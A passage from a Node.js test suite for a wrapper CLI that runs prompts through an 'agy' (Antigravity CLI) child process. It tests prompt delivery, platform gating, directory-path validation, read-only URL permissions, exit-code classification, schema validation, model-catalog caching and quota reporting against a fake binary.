    assert.deepEqual(r2.json?.changed_files?.added, ['committed.txt']);
    assert.equal(r2.json?.changed_files?.unexpected_in_readonly, true);
    assert.ok((r2.json?.warnings ?? []).some((w) => /unexpected.*read-only/i.test(w)));
  });
});

test('16i. doctor rejects --model-without---mode, propagates models_check/config_check failures, and models strips ANSI with exit_code', async () => {
  // Missing --mode even though --model is present
  const helpWithoutMode = [
    'Usage of agy:',
    '  --model string',
    '  --input-format string',
    '  --output-format string',
    '  --settings string',
    '  --print-timeout duration',
    '  --add-dir string',
    '  --disable-slash-commands',
  ].join('\n');
  const d1 = await runWrapperAsync(['doctor'], { env: { FAKE_AGY_HELP_TEXT: helpWithoutMode } });
  assert.equal(d1.code, EXIT.AGY_FAILED);
  assert.equal(d1.json?.ok, false);
  assert.equal(d1.json?.exit_code, EXIT.AGY_FAILED);
  assert.deepEqual(d1.json?.help_flags?.missing, ['--mode']);

  // models_check failure propagates non-zero exit_code
  const d2 = await runWrapperAsync(['doctor'], {
    env: { FAKE_AGY_MODELS_EXIT: '1', FAKE_AGY_MODELS_STDERR: 'backend error' },
  });
  assert.equal(d2.code, EXIT.AGY_FAILED);
  assert.equal(d2.json?.ok, false);
  assert.equal(d2.json?.exit_code, EXIT.AGY_FAILED);
  assert.equal(d2.json?.models_check?.ok, false);

  // config_check auth failure propagates AUTH_REQUIRED (11)
  const d3 = await runWrapperAsync(['doctor'], {
    env: { FAKE_AGY_CONFIG_EXIT: '1', FAKE_AGY_CONFIG_STDERR: 'UNAUTHENTICATED: not logged in' },
  });
  assert.equal(d3.code, EXIT.AUTH_REQUIRED);
  assert.equal(d3.json?.status, 'AUTH_REQUIRED');
  assert.equal(d3.json?.exit_code, EXIT.AUTH_REQUIRED);

  // models strips ANSI codes and emits exit_code: 0
  const ansiModels = '\x1b[36mFetching available models...\x1b[0m\n\x1b[32mgemini-3-pro\x1b[0m  Gemini 3 Pro\n';
  const mRes = await runWrapperAsync(['models'], { env: { FAKE_AGY_MODELS_STDOUT: ansiModels } });
  assert.equal(mRes.code, EXIT.SUCCESS);
  assert.equal(mRes.json?.exit_code, EXIT.SUCCESS);
  assert.deepEqual(mRes.json?.models, [{ slug: 'gemini-3-pro', name: 'Gemini 3 Pro' }]);
  assert.deepEqual(parseModelsOutput(ansiModels), [{ slug: 'gemini-3-pro', name: 'Gemini 3 Pro' }]);
});

test('16j. --stdin prompt input and --output-file write on success', async () => {
  await withTempDir(async (dir) => {
    const outFile = path.join(dir, 'nested', 'result.json');
    const res = await runWrapperAsync(
      ['run', '--stdin', '--cwd', dir, '--no-git-diff', '--output-file', outFile],
      { stdin: 'Prompt supplied via stdin.' },
    );
    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    assert.equal(fs.existsSync(outFile), true, 'Expected --output-file to be written on success');
    const written = JSON.parse(fs.readFileSync(outFile, 'utf8'));
    assert.equal(written.ok, true);
    assert.equal(written.status, 'SUCCESS');
    assert.equal(written.exit_code, 0);
  });
});

// ---------------------------------------------------------------------------
// 17. Cross-platform Linux, WSL, macOS, and Windows offline portability tests
// ---------------------------------------------------------------------------
test('17a. evaluateAutoSupport, parseSemver anchoring, and isWsl across linux, darwin, WSL, and win32', () => {
  // Anchored semver ignores 4-part strings like 1.2.3.4 or embedded numbers
  assert.equal(parseSemver('build 10.0.26100.1234'), null);
  assert.deepEqual(parseSemver('agy version 1.5.16'), { major: 1, minor: 5, patch: 16, raw: '1.5.16' });

  // Linux
  assert.equal(evaluateAutoSupport('1.3.4', { platform: 'linux', release: '6.8.0', env: {} }).supported, false);
  const linOk = evaluateAutoSupport('1.3.5', { platform: 'linux', release: '6.8.0', env: {} });
  assert.equal(linOk.supported, true);
  assert.equal(linOk.is_wsl, false);
  assert.match(linOk.note ?? '', /user namespaces/i);

  // macOS
  assert.equal(evaluateAutoSupport('1.3.4', { platform: 'darwin', release: '24.0.0', env: {} }).supported, false);
  assert.equal(evaluateAutoSupport('1.3.5', { platform: 'darwin', release: '24.0.0', env: {} }).supported, true);

  // WSL detection via WSL_DISTRO_NAME and via kernel release string
  assert.equal(isWsl({ platform: 'linux', release: '6.8.0', env: { WSL_DISTRO_NAME: 'Ubuntu' } }), true);
  assert.equal(isWsl({ platform: 'linux', release: '5.15.153.1-microsoft-standard-WSL2', env: {} }), true);
  assert.equal(isWsl({ platform: 'win32', release: '10.0.26100', env: { WSL_DISTRO_NAME: 'Ubuntu' } }), false);
  const wslOk = evaluateAutoSupport('1.5.16', {
    platform: 'linux',
    release: '5.15.153.1-microsoft-standard-WSL2',
    env: { WSL_DISTRO_NAME: 'Ubuntu' },
  });
  assert.equal(wslOk.supported, true);
  assert.equal(wslOk.is_wsl, true);
  assert.match(wslOk.note ?? '', /WSL2/i);

  // Windows build gating
  assert.equal(evaluateAutoSupport('1.5.16', { platform: 'win32', release: '10.0.19045', env: {} }).supported, false);
  assert.equal(evaluateAutoSupport('1.5.16', { platform: 'win32', release: '10.0.22631', env: {} }).supported, false);
  assert.equal(evaluateAutoSupport('1.4.4', { platform: 'win32', release: '10.0.26100', env: {} }).supported, true);

  // AGY_TEST_PLATFORM must NOT be honored when AGY_BIN is unset
  const realPlatformRes = evaluateAutoSupport('1.5.16', {
    env: { AGY_TEST_PLATFORM: 'bogus-os', AGY_TEST_OS_RELEASE: '0.0.0' },
  });
  assert.equal(realPlatformRes.platform, process.platform);
});

test('17b. POSIX HOST_SANDBOX_RE (permission denied, operation not permitted, EROFS) returns exit 2 HOST_SANDBOX_DENIED, not exit 15', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Test POSIX host sandbox errors.');
    const posixErrors = [
      'Error: open /home/user/.gemini/antigravity-cli/state.db: permission denied',
      'Error: mkdir /home/user/.gemini/antigravity-cli/cache: operation not permitted',
      'Error: open /home/user/.gemini/antigravity-cli/config.json: EROFS: read-only file system',
    ];
    for (const errLine of posixErrors) {
      const res = await runWrapperAsync(['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'], {
        env: {
          FAKE_AGY_SCENARIO: 'posix_host_sandbox_denied',
          FAKE_AGY_POSIX_SANDBOX_ERR: errLine,
        },
      });
      assert.equal(res.code, EXIT.AGY_FAILED, `Expected exit 2 (not 15) for: ${errLine}`);
      assert.equal(res.json?.status, 'AGY_FAILED');
      assert.match(res.json?.error ?? '', /HOST_SANDBOX_DENIED/);
    }
  });
});

test('17c. POSIX validateDirectoryPath rejects /, /home, /home/user, accepts /home/user/repo, and fails closed on realpath error', () => {
  const fakeStat = () => ({ isDirectory: () => true });
  const fakeReal = (p) => p;
  const posixOpts = { platform: 'linux', homeDir: '/home/user', statSync: fakeStat, realpathSync: fakeReal };

  assert.throws(() => validateDirectoryPath('/', '--cwd', posixOpts), /filesystem root/i);
  assert.throws(() => validateDirectoryPath('/home', '--cwd', posixOpts), /home directory ancestor/i);
  assert.throws(() => validateDirectoryPath('/home/user', '--cwd', posixOpts), /home directory/i);

  assert.equal(validateDirectoryPath('/home/user/repo', '--cwd', posixOpts), '/home/user/repo');
  // Case-sensitive on POSIX: /home/User != /home/user
  assert.equal(validateDirectoryPath('/home/User', '--cwd', posixOpts), '/home/User');
  // POSIX //tmp/... is not falsely rejected as Windows UNC
  assert.equal(validateDirectoryPath('//tmp/workspace', '--cwd', posixOpts), '/tmp/workspace');
  // Fail-closed if realpath fails on target dir
  assert.throws(
    () => validateDirectoryPath('/home/user/repo', '--cwd', {
      platform: 'linux',
      homeDir: '/home/user',
      statSync: fakeStat,
      realpathSync: () => { throw new Error('EACCES'); },
    }),
    /Failed to resolve real path/i,
  );
});

test('17d. WSL /mnt/* mount detection helper', () => {
  assert.equal(isWslWindowsMount('/mnt/c/Users/alice/repo'), true);
  assert.equal(isWslWindowsMount('/mnt/d'), true);
  assert.equal(isWslWindowsMount('/mnt/C/work'), true);
  assert.equal(isWslWindowsMount('/home/alice/repo'), false);
  assert.equal(isWslWindowsMount('/mnt/data/repo'), false);
});

// ---------------------------------------------------------------------------
// 18. General-purpose --prompt CLI convenience & SKILL.md general-purpose contract
// ---------------------------------------------------------------------------
test('18. --prompt delivers via stream-json stdin, rejects invalid/conflicting forms (exit 1), and SKILL.md stays general-purpose with Write + --prompt-file', async () => {
  // Verify usageText() and --help mention --prompt <text> and prefer --prompt-file
  assert.match(usageText(), /--prompt <text>/);
  assert.match(usageText(), /--prompt-file/);
  const helpRes = await runWrapperAsync(['--help']);
  assert.equal(helpRes.code, EXIT.SUCCESS);
  assert.equal(helpRes.json, null, '--help without --json must emit plain text');
  assert.match(helpRes.stdout, /--prompt <text>/);
  const helpJsonRes = await runWrapperAsync(['--help', '--json']);
  assert.equal(helpJsonRes.code, EXIT.SUCCESS);
  assert.match(helpJsonRes.json?.usage ?? '', /--prompt <text>/);

  await withTempDir(async (dir) => {
    // 1. --prompt "Hello" delivers cleanly via stream-json stdin and never via argv to agy
    const recordFile = path.join(dir, 'inline-prompt-record.json');
    const expectedSha = crypto.createHash('sha256').update('Hello', 'utf8').digest('hex');
    const okRes = await runWrapperAsync(
      ['run', '--prompt', 'Hello', '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'echo_prompt_hash', FAKE_AGY_RECORD_FILE: recordFile } },
    );
    assert.equal(okRes.code, EXIT.SUCCESS);
    assert.equal(okRes.json?.ok, true);
    assert.equal(okRes.json?.structured_output?.byteLength, 5);
    assert.equal(okRes.json?.structured_output?.sha256, expectedSha);

    const rec = JSON.parse(fs.readFileSync(recordFile, 'utf8'));
    assert.ok(!rec.argv.includes('--prompt'), 'agy child argv must never receive --prompt');
    assert.ok(!rec.argv.includes('Hello'), 'agy child argv must never receive prompt text');
    assert.ok(rec.argv.includes('--input-format') && rec.argv.includes('stream-json'));

    // 1b. --prompt=-dash-prefixed delivers "-dash-prefixed" intact over stream-json stdin
    const dashRecordFile = path.join(dir, 'inline-dash-record.json');
    const expectedDashSha = crypto.createHash('sha256').update('-dash-prefixed', 'utf8').digest('hex');
    const dashRes = await runWrapperAsync(
      ['run', '--prompt=-dash-prefixed', '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'echo_prompt_hash', FAKE_AGY_RECORD_FILE: dashRecordFile } },
    );
    assert.equal(dashRes.code, EXIT.SUCCESS);
    assert.equal(dashRes.json?.ok, true);
    assert.equal(dashRes.json?.structured_output?.byteLength, '-dash-prefixed'.length);
    assert.equal(dashRes.json?.structured_output?.sha256, expectedDashSha);
    const dashRec = JSON.parse(fs.readFileSync(dashRecordFile, 'utf8'));
    assert.ok(!dashRec.argv.includes('-dash-prefixed'), 'agy child argv must never receive dash-prefixed prompt text');

    // 2. Reject conflicting prompt sources, duplicate --prompt, empty/whitespace --prompt, flag-swallowing, and trailing --prompt (exit 1, never spawned)
    const promptPath = writePromptFile(dir, 'File prompt.');
    const badCases = [
      ['run', '--prompt', 'Hello', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      ['run', '--prompt', 'Hello', '--stdin', '--cwd', dir, '--no-git-diff'],
      ['run', '--prompt', 'One', '--prompt', 'Two', '--cwd', dir, '--no-git-diff'],
      ['run', '--prompt', '', '--cwd', dir, '--no-git-diff'],
      ['run', '--prompt', '   \t\n  ', '--cwd', dir, '--no-git-diff'],
      ['run', '--prompt', '--read-only', '--cwd', dir, '--no-git-diff'],
      ['run', '--prompt', '--stdin', '--cwd', dir, '--no-git-diff'],
      ['run', '--cwd', dir, '--no-git-diff', '--prompt'],
    ];
    for (let i = 0; i < badCases.length; i += 1) {
      const marker = path.join(dir, `inline-bad-${i}.log`);
      const res = await runWrapperAsync(badCases[i], { env: { FAKE_AGY_SPAWN_MARKER: marker } });
      assert.equal(res.code, EXIT.USAGE_ERROR, `Expected exit 1 for ${badCases[i].join(' ')}`);
      assert.equal(res.json?.status, 'USAGE_ERROR');
      assert.equal(res.json?.ok, false);
      assert.equal(fs.existsSync(marker), false, `fake-agy must not be spawned for ${badCases[i].join(' ')}`);
    }

    // 3. Reject --prompt containing NUL (\0) byte with USAGE_ERROR (exit 1)
    // (Tested directly via parseRunArgs because OS/Node spawn rejects NUL in process argv.)
    assert.throws(
      () => parseRunArgs(['--prompt', 'hello\0world', '--cwd', dir]),
      (err) => err?.exitCode === EXIT.USAGE_ERROR && err?.status === 'USAGE_ERROR' && /NUL/i.test(err.message),
    );
  });

  // 4. Confirm SKILL.md contains no bug-bounty/malware/exploit wording and still requires --prompt-file via Write
  const skillText = fs.readFileSync(path.join(REPO_ROOT, 'skills', 'delegate', 'SKILL.md'), 'utf8');
  assert.doesNotMatch(skillText, /\b(?:bug[- ]?bounty|malware|exploits?|hostile)\b/i);
  assert.match(skillText, /^# Delegate to Antigravity CLI/m);
  assert.match(skillText, /`Write`/);
  assert.match(skillText, /--prompt-file/);
  const fencedBlocks = skillText.match(/```[\s\S]*?```/g) ?? [];
  for (const block of fencedBlocks) {
    assert.doesNotMatch(block, /--prompt(?!-file)\b/, 'SKILL.md code blocks must use --prompt-file, never inline --prompt');
  }
});

// ---------------------------------------------------------------------------
// 19. --read-only --allow-url & standalone --allow-url rejection
// ---------------------------------------------------------------------------
test('19. --read-only --allow-url passes read_url(*) allowlist in --settings; --allow-url alone is rejected (exit 1)', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Inspect docs URL.');
    const recordFile = path.join(dir, 'allow-url-record.json');

    const okRes = await runWrapperAsync(
      ['run', '--read-only', '--allow-url', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_RECORD_FILE: recordFile } },
    );
    assert.equal(okRes.code, EXIT.SUCCESS);
    assert.equal(okRes.json?.ok, true);
    assert.equal(okRes.json?.mode, 'read-only');

    const rec = JSON.parse(fs.readFileSync(recordFile, 'utf8'));
    const settingsIdx = rec.argv.indexOf('--settings');
    assert.notEqual(settingsIdx, -1);
    assert.equal(rec.argv[settingsIdx + 1], READ_ONLY_URL_SETTINGS);
    const parsedSettings = JSON.parse(rec.argv[settingsIdx + 1]);
    assert.deepEqual(parsedSettings.permissions.allow, ['read_url(*)']);
    assert.deepEqual(parsedSettings.permissions.ask, ['write_file(*)', 'command(*)']);

    // --allow-url without --read-only must fail upfront with exit 1 and never spawn agy
    const marker = path.join(dir, 'allow-url-bad.log');
    const badRes = await runWrapperAsync(
      ['run', '--allow-url', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SPAWN_MARKER: marker } },
    );
    assert.equal(badRes.code, EXIT.USAGE_ERROR);
    assert.equal(badRes.json?.status, 'USAGE_ERROR');
    assert.equal(badRes.json?.ok, false);
    assert.equal(badRes.json?.dispatched, false);
    assert.equal(fs.existsSync(marker), false);
  });
});

// ---------------------------------------------------------------------------
// 20. External-kill / OOM exit 137 discriminator
// ---------------------------------------------------------------------------
test('20. Exit 137 classifies as EXTERNAL_KILL_OR_OOM (exit 2), not TIMEOUT', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Trigger OOM exit 137.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'exit_137_oom' } },
    );
    assert.equal(res.code, EXIT.AGY_FAILED);
    assert.equal(res.json?.ok, false);
    assert.equal(res.json?.status, 'EXTERNAL_KILL_OR_OOM');
    assert.notEqual(res.json?.status, 'TIMEOUT');
    assert.equal(res.json?.exit_code, EXIT.AGY_FAILED);
    assert.equal(res.json?.dispatched, true);
    assert.match(res.json?.error ?? '', /137|SIGKILL|out-of-memory/i);
  });
});

// ---------------------------------------------------------------------------
// 21. Live "Authentication required" instant fail-fast
// ---------------------------------------------------------------------------
test('21. Live "Authentication required" output kills hung child promptly (<5s) and exits 11 AUTH_REQUIRED with auth_url', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Trigger interactive auth hang.');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'auth_prompt' } },
    );
    assert.equal(res.code, EXIT.AUTH_REQUIRED);
    assert.equal(res.json?.ok, false);
    assert.equal(res.json?.status, 'AUTH_REQUIRED');
    assert.equal(res.json?.exit_code, EXIT.AUTH_REQUIRED);
    assert.ok(res.durationMs < 5000, `Expected instant auth fail-fast (<5s), took ${res.durationMs}ms`);
    assert.equal(
      res.json?.auth_url,
      'https://accounts.google.com/o/oauth2/auth?fake=1',
      'Expected auth_url field in JSON envelope for AUTH_REQUIRED',
    );
    assert.match(res.json?.error ?? '', /https:\/\/accounts\.google\.com\/o\/oauth2\/auth\?fake=1/);
  });
});

// ---------------------------------------------------------------------------
// 22. antigravity-cli#848 salvage + local --json-schema post-response validation
// ---------------------------------------------------------------------------
test('22. antigravity-cli#848 structured_output salvage (exit 0 + warning) and local --json-schema validation', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Return structured output.');
    const schema = JSON.stringify({
      type: 'object',
      required: ['summary', 'items'],
      properties: {
        summary: { type: 'string' },
        items: { type: 'array', items: { type: 'string' } },
      },
      additionalProperties: false,
    });

    // 22a. ERROR result with valid structured_output is salvaged (exit 0 + warning)
    const salvageRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--json-schema', schema],
      { env: { FAKE_AGY_SCENARIO: 'error_848_salvage' } },
    );
    assert.equal(salvageRes.code, EXIT.SUCCESS);
    assert.equal(salvageRes.json?.ok, true);
    assert.equal(salvageRes.json?.status, 'SUCCESS');
    assert.deepEqual(salvageRes.json?.structured_output, { summary: 'ok', items: ['a'] });
    assert.ok(
      (salvageRes.json?.warnings ?? []).some((w) => /#848|Salvaged valid structured_output/i.test(w)),
      `Expected #848 salvage warning, got: ${JSON.stringify(salvageRes.json?.warnings)}`,
    );

    // 22b. Valid structured_output against --json-schema on SUCCESS -> exit 0
    const validRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--json-schema', schema],
      { env: { FAKE_AGY_STRUCTURED_JSON: JSON.stringify({ summary: 'good', items: ['x', 'y'] }) } },
    );
    assert.equal(validRes.code, EXIT.SUCCESS);
    assert.equal(validRes.json?.ok, true);
    assert.deepEqual(validRes.json?.structured_output, { summary: 'good', items: ['x', 'y'] });

    // 22c. Missing required field -> SCHEMA_VALIDATION_FAILED (exit 2) with schema_errors
    const missingFieldRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--json-schema', schema],
      { env: { FAKE_AGY_STRUCTURED_JSON: JSON.stringify({ summary: 'missing items' }) } },
    );
    assert.equal(missingFieldRes.code, EXIT.AGY_FAILED);
    assert.equal(missingFieldRes.json?.ok, false);
    assert.equal(missingFieldRes.json?.status, 'SCHEMA_VALIDATION_FAILED');
    assert.ok(Array.isArray(missingFieldRes.json?.schema_errors) && missingFieldRes.json.schema_errors.length > 0);
    assert.ok(missingFieldRes.json.schema_errors.some((e) => /items.*missing required/i.test(e)));

    // 22d. Wrong property type -> SCHEMA_VALIDATION_FAILED (exit 2) with schema_errors
    const wrongTypeRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--json-schema', schema],
      { env: { FAKE_AGY_STRUCTURED_JSON: JSON.stringify({ summary: 12345, items: ['a'] }) } },
    );
    assert.equal(wrongTypeRes.code, EXIT.AGY_FAILED);
    assert.equal(wrongTypeRes.json?.ok, false);
    assert.equal(wrongTypeRes.json?.status, 'SCHEMA_VALIDATION_FAILED');
    assert.ok(Array.isArray(wrongTypeRes.json?.schema_errors) && wrongTypeRes.json.schema_errors.length > 0);
    assert.ok(wrongTypeRes.json.schema_errors.some((e) => /summary.*expected type string/i.test(e)));
  });
});

// ---------------------------------------------------------------------------
// 23. --digest-warn-chars warning & silent disable at 0
// ---------------------------------------------------------------------------
test('23. --digest-warn-chars warns when response exceeds limit and stays silent when set to 0', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Return verbose output.');
    const longResp = 'A'.repeat(250);

    const warnRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--digest-warn-chars', '100'],
      { env: { FAKE_AGY_RESPONSE: longResp } },
    );
    assert.equal(warnRes.code, EXIT.SUCCESS);
    assert.ok(
      (warnRes.json?.warnings ?? []).some((w) => /exceeds --digest-warn-chars threshold \(100\)/i.test(w)),
      `Expected digest warning, got: ${JSON.stringify(warnRes.json?.warnings)}`,
    );

    const silentRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--digest-warn-chars', '0'],
      { env: { FAKE_AGY_RESPONSE: longResp } },
    );
    assert.equal(silentRes.code, EXIT.SUCCESS);
    assert.equal(
      (silentRes.json?.warnings ?? []).some((w) => /digest-warn-chars/i.test(w)),
      false,
      'Expected no digest warning when --digest-warn-chars is 0',
    );
  });
});

// ---------------------------------------------------------------------------
// 24. models cache + --refresh + effort reconciliation + dynamic alias + hints
// ---------------------------------------------------------------------------
test('24. models 24h fingerprinted cache, --refresh bust, effort conflict guard, dynamic alias resolution, and Available models hints', async () => {
  await withTempDir(async (dir) => {
    const cacheDir = path.join(dir, 'cache');
    const fakeHome = path.join(dir, 'home');
    const agySettingsDir = path.join(fakeHome, '.gemini', 'antigravity-cli');
    fs.mkdirSync(agySettingsDir, { recursive: true });
    fs.writeFileSync(path.join(agySettingsDir, 'settings.json'), JSON.stringify({ theme: 'dark' }), 'utf8');

    const catalogText = [
      'Fetching available models...',
      'gemini-3-pro-high  Gemini 3 Pro (High)',
      'gemini-3-flash-high  Gemini 3 Flash (High)',
      'claude-sonnet-4-6  Claude Sonnet 4.6',
    ].join('\r\n') + '\r\n';

    const marker = path.join(dir, 'models-cache-marker.log');
    const sharedEnv = {
      CLAUDE_AGY_CACHE_DIR: cacheDir,
      CLAUDE_AGY_HOME: fakeHome,
      FAKE_AGY_MODELS_STDOUT: catalogText,
      FAKE_AGY_SPAWN_MARKER: marker,
    };

    // 24a. First models call populates cache (cached: false)
    const m1 = await runWrapperAsync(['models'], { env: sharedEnv });
    assert.equal(m1.code, EXIT.SUCCESS);
    assert.equal(m1.json?.cached, false);
    assert.equal(m1.json?.models?.length, 3);
    assert.equal(readSpawnLog(marker).length, 1);

    // 24b. Second models call hits 24h cache without spawning fake-agy (cached: true)
    const m2 = await runWrapperAsync(['models'], { env: sharedEnv });
    assert.equal(m2.code, EXIT.SUCCESS);
    assert.equal(m2.json?.cached, true);
    assert.deepEqual(m2.json?.models, m1.json?.models);
    assert.equal(readSpawnLog(marker).length, 1, 'Cache hit must not spawn agy');

    // 24c. --refresh busts cache and spawns fake-agy again
    const m3 = await runWrapperAsync(['models', '--refresh'], { env: sharedEnv });
    assert.equal(m3.code, EXIT.SUCCESS);
    assert.equal(m3.json?.cached, false);
    assert.equal(readSpawnLog(marker).length, 2, '--refresh must spawn agy');

    // 24d. Changing settings.json changes fingerprint and misses cache
    fs.writeFileSync(path.join(agySettingsDir, 'settings.json'), JSON.stringify({ theme: 'light' }), 'utf8');
    const m4 = await runWrapperAsync(['models'], { env: sharedEnv });
    assert.equal(m4.code, EXIT.SUCCESS);
    assert.equal(m4.json?.cached, false);
    assert.equal(readSpawnLog(marker).length, 3, 'Changed settings.json fingerprint must bust cache');

    const promptPath = writePromptFile(dir, 'Model resolution tests.');

    // 24e. Effort-suffix conflict guard: slug mismatch -> exit 1 without spawn
    const conflictMarker = path.join(dir, 'conflict-marker.log');
    const conflictRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--model', 'gemini-3-pro-high', '--effort', 'low'],
      { env: { ...sharedEnv, FAKE_AGY_SPAWN_MARKER: conflictMarker } },
    );
    assert.equal(conflictRes.code, EXIT.USAGE_ERROR);
    assert.equal(conflictRes.json?.status, 'USAGE_ERROR');
    assert.equal(fs.existsSync(conflictMarker), false);

    // 24f. Display-name effort rewrite -> succeeds with rewritten --model and no --effort
    const rewriteRec = path.join(dir, 'rewrite-record.json');
    const rewriteRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--model', 'Gemini 3.1 Pro (High)', '--effort', 'low'],
      { env: { ...sharedEnv, FAKE_AGY_RECORD_FILE: rewriteRec } },
    );
    assert.equal(rewriteRes.code, EXIT.SUCCESS);
    const rr = JSON.parse(fs.readFileSync(rewriteRec, 'utf8'));
    assert.equal(rr.argv[rr.argv.indexOf('--model') + 1], 'Gemini 3.1 Pro (Low)');
    assert.equal(rr.argv.includes('--effort'), false, 'Redundant --effort should be omitted after display-name rewrite');

    // 24g. Dynamic alias resolution ("flash" -> live cached catalog "gemini-3-flash-high")
    const aliasRec = path.join(dir, 'alias-record.json');
    const aliasRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--model', 'flash'],
      { env: { ...sharedEnv, FAKE_AGY_RECORD_FILE: aliasRec } },
    );
    assert.equal(aliasRes.code, EXIT.SUCCESS);
    const ar = JSON.parse(fs.readFileSync(aliasRec, 'utf8'));
    assert.equal(ar.argv[ar.argv.indexOf('--model') + 1], 'gemini-3-flash-high');
    assert.ok((aliasRes.json?.warnings ?? []).some((w) => /Resolved model "flash" -> "gemini-3-flash-high"/i.test(w)));

    const missingFamilyRecord = path.join(dir, 'missing-family.json');
    const missingFamily = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--read-only', '--model', 'Gemini Neon'],
      { env: { ...sharedEnv, FAKE_AGY_RECORD_FILE: missingFamilyRecord } },
    );
    assert.equal(missingFamily.code, EXIT.MODEL_UNAVAILABLE);
    assert.match(missingFamily.json.error, /Gemini Neon.*catalog/);
    assert.equal(fs.existsSync(missingFamilyRecord), false, 'Unavailable family must not start an AGY turn');

    // 24h. Explicit nonexistent version is NEVER silently downgraded
    const explicitRec = path.join(dir, 'explicit-record.json');
    const explicitRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--model', 'gemini-99-flash'],
      { env: { ...sharedEnv, FAKE_AGY_RECORD_FILE: explicitRec, FAKE_AGY_SCENARIO: 'model_unavailable_list' } },
    );
    assert.equal(explicitRes.code, EXIT.MODEL_UNAVAILABLE);
    assert.equal(explicitRes.json?.status, 'MODEL_UNAVAILABLE');
    const er = JSON.parse(fs.readFileSync(explicitRec, 'utf8'));
    assert.equal(er.argv[er.argv.indexOf('--model') + 1], 'gemini-99-flash', 'Explicit version must not be silently downgraded');
    assert.deepEqual(explicitRes.json?.available_models, ['gemini-4-neon-high', 'gemini-4-hydrogen-high']);
  });
});

// ---------------------------------------------------------------------------
// 25. dispatched boolean & provenance block
// ---------------------------------------------------------------------------
test('25. dispatched is false on preflight failure and true on spawned turn, with full provenance block', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Check provenance.');

    // Preflight failure (usage error) -> dispatched: false
    const preFail = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--yolo'],
    );
    assert.equal(preFail.code, EXIT.USAGE_ERROR);
    assert.equal(preFail.json?.dispatched, false);

    // Preflight failure (Auto OS unsupported) -> dispatched: false
    const autoFail = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { AGY_TEST_PLATFORM: 'win32', AGY_TEST_OS_RELEASE: '10.0.19045' } },
    );
    assert.equal(autoFail.code, EXIT.AUTO_UNAVAILABLE);
    assert.equal(autoFail.json?.dispatched, false);

    // Spawned turn -> dispatched: true + full provenance block
    const okRes = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--model', 'gemini-3-pro'],
    );
    assert.equal(okRes.code, EXIT.SUCCESS);
    assert.equal(okRes.json?.dispatched, true);
    const prov = okRes.json?.provenance;
    assert.ok(prov && typeof prov === 'object', 'Expected provenance object in envelope');
    assert.equal(prov.agy_version, '1.5.16');
    assert.equal(prov.platform, process.platform);
    assert.equal(typeof prov.is_wsl, 'boolean');
    assert.equal(prov.transport, 'stream-json');
    assert.equal(prov.mode, 'auto');
    assert.equal(prov.model, 'gemini-3-pro');
    assert.equal(path.resolve(prov.cwd).toLowerCase(), path.resolve(dir).toLowerCase());
    assert.equal(typeof prov.duration_ms, 'number');
    assert.ok(prov.duration_ms >= 0);
  });
});

// ---------------------------------------------------------------------------
// 26. quota subcommand & deeper doctor audits
// ---------------------------------------------------------------------------
test('26a. quota subcommand runs /usage, /credits, /quota and handles partial failure and AUTH_REQUIRED', async () => {
  const okRes = await runWrapperAsync(['quota']);
  assert.equal(okRes.code, EXIT.SUCCESS);
  assert.equal(okRes.json?.ok, true);
  assert.equal(okRes.json?.status, 'SUCCESS');
  assert.equal(okRes.json?.usage?.ok, true);
  assert.equal(okRes.json?.usage?.parsed?.command, '/usage');
  assert.equal(okRes.json?.credits?.ok, true);
  assert.equal(okRes.json?.credits?.parsed?.command, '/credits');
  assert.equal(okRes.json?.quota?.ok, true);
  assert.equal(okRes.json?.quota?.parsed?.command, '/quota');
  assert.deepEqual(okRes.json?.warnings, []);

  // Partial failure succeeds with warning
  const partialRes = await runWrapperAsync(['quota'], {
    env: { FAKE_AGY_QUOTA_SCENARIO: 'partial_fail' },
  });
  assert.equal(partialRes.code, EXIT.SUCCESS);
  assert.equal(partialRes.json?.ok, true);
  assert.equal(partialRes.json?.credits?.ok, false);
